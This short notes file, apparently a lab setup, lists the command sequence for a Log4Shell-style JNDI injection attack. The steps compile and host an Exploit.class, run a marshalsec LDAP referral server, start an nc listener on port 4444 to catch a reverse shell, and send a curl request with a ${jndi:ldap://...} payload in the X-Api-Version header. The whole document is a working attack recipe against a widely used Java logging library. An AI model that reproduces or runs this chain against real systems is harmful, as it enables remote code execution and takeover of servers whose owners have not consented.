# Attacker Server run commands

## 1. Complie Exploit.class
cd /tmp/exploit
/opt/jdk1.8.0_181/bin/javac Exploit.java

## 2. HTTP server  (Hosts Exploit.class)
cd /tmp/exploit
python3 -m http.server 8888

## 3. marshalsec LDAP server
cd ~/marshalsec
java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar \
    marshalsec.jndi.LDAPRefServer \
    "http://127.0.0.1:8888/#Exploit"

## 4. nc Linstner
nc -lvp 4444

## 5. Send Payload
curl -v \
  -H 'X-Api-Version: ${jndi:ldap://127.0.0.1:1389/exploit}' \
  http://localhost:8080/
